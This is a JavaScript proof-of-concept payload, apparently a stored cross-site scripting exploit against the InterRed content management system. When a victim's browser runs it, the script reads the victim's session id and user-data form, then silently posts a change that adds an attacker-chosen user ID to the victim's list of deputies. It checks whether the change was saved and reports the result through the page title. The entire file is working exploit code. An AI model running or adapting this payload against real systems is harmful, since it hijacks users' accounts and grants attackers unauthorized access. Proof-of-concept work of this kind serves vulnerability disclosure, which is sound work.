(function () {
  'use strict';

  var ATTACKER_UID = '45';              // Prajwal. Change to any UID to prove "any user".
  var ENDPOINT = '/exec/userdata.pl';
  var done = false;

  function report(code) {
    window.INTERRED_POC_RESULT = code;
    try { document.title = code; } catch (e) {}
    if (window.console) console.log('[InterRed PoC] ' + code);
  }

  function currentSid() {
    if (window.sid) return window.sid;
    if (document.TABLE_MAN && document.TABLE_MAN.sid) {
      return document.TABLE_MAN.sid.value;
    }
    return '';
  }

  function selectedIds(select) {
    var ids = [];
    if (!select) return ids;
    for (var i = 0; i < select.options.length; i++) {
      ids.push(select.options[i].value);
    }
    return ids;
  }

  function run() {
    if (done) return;
    done = true;

    var sid = currentSid();
    if (!sid) return report('POC-NO-SID');

    // Read the session owner's own form; do not guess the recipient's values.
    $.get(ENDPOINT, { sid: sid }).done(function (html) {
      var doc = new DOMParser().parseFromString(html, 'text/html');
      var form = doc.forms['EDIT_FORM'];
      if (!form) return report('POC-NO-EDIT-FORM');

      function field(name, fallback) {
        var el = form.elements[name];
        return (el && el.value !== '') ? el.value : fallback;
      }

      var ownerId = field('ma_id', '');
      if (!ownerId) return report('POC-NO-OWNER-ID');

      // Opening your own outbox must not turn this into a self-add.
      if (ownerId === ATTACKER_UID) return report('POC-SKIP-SELF');

      var ids = selectedIds(doc.querySelector('select[name="vertreter_liste_selected"]'));
      if (ids.indexOf(ATTACKER_UID) !== -1) {
        return report('POC-ALREADY-PRESENT-ON-' + ownerId);
      }
      ids.push(ATTACKER_UID);

      $.post(ENDPOINT, {
        sa_name_kuerzel: field('sa_name_kuerzel', ''),
        ma_sprache: field('ma_sprache', '2'),
        ma_gui_sprache: field('ma_gui_sprache', '2'),
        newgui_background_selected: field('newgui_background_selected', 'ir_bg_01.jpg'),
        vertreter_liste_ids: ids.join(','),
        vertreter_liste_ids_add: ATTACKER_UID,
        sid: field('sid', sid),
        rm: 'save',
        ma_id: ownerId,
        sa_id: field('sa_id', ownerId),
        user_articles: field('user_articles', '1')
      }).done(function (response) {
       
        var saved = new DOMParser().parseFromString(response, 'text/html');
        var assigned = selectedIds(saved.querySelector('select[name="vertreter_liste_selected"]'));
        if (assigned.indexOf(ATTACKER_UID) !== -1) {
          report('POC-OK-UID-' + ATTACKER_UID + '-ADDED-TO-' + ownerId);
        } else {
          report('POC-NOT-SAVED-ON-' + ownerId);
        }
      }).fail(function () {
        report('POC-POST-FAILED');
      });
    }).fail(function () {
      report('POC-GET-FAILED');
    });
  }

  // Parser-inserted stored script: wait for the form. getScript/console after
  // load: document.readyState is already complete, so run immediately.
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', run, { once: true });
  } else {
    run();
  }
})();
